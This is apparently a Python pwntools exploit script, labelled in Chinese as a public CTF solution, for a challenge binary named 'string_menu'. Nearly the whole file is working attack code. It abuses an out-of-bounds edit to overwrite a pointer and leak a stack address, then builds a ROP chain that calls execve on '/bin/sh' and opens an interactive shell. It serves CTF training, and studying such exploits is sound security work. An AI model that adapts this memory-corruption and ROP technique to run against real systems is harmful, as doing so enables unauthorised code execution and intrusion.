#!/usr/bin/env python3
# string_menu / AWDU —— 公开题解完整 exp（山警网络空间安全实验室）
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success(hex(x))
sl = lambda x: p.sendline(x)
s = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './string_menu'
p = process(file_name)
# p = remote('HOST', PORT)
elf = ELF(file_name)

pie = 0


def dbg(*addrs):
    pay = ''
    if pie:
        for i in addrs:
            pay += 'b *$rebase(' + str(i) + ')\n'
    else:
        for i in addrs:
            pay += 'b *' + str(i) + '\n'
    gdb.attach(p, pay)


def cd(choose):
    rt("Choice: ")
    sl(str(choose))


def add(content=b'a'):
    cd(1)
    rt("Enter string content: ")
    sl(content)


def edit(idx, content):
    cd(2)
    rt("Enter string index: ")
    sl(str(idx))
    rt("chars):")
    sl(content)


def free(idx):
    cd(3)
    rt("Enter string index: ")
    sl(str(idx))


def show(idx):
    cd(5)
    rt("index to view: ")
    sl(str(idx))


def exp():
    add(b'ac' * 0x10)
    add(b'b' * 0x100)
    add(b'c' * 0x20)
    add(b'd' * 0x20)

    # 越界写：把指针槽改到可读地址
    edit(171, flat(0x100d018))
    show(0)
    rt("Content: ")
    stack = ru(6) - 0x2460 + 0x320
    pr(stack)

    edit(171, flat(stack, 0x100))

    rdi = 0x00000000010033d6
    rsi = 0x00000000010033d4
    mov_rax_rsi = 0x0000000001009d97
    syscall = 0x00000000010029a8
    gadget = 0x0000000001009dd9

    pay = flat(rsi, 59, 0, 0, mov_rax_rsi, rdi, stack + 0x68, 0, rsi, 0, 0, 0, gadget)
    pay += b'/bin/sh\x00'

    edit(0, pay)

    cd(8)
    it()


if __name__ == '__main__':
    exp()
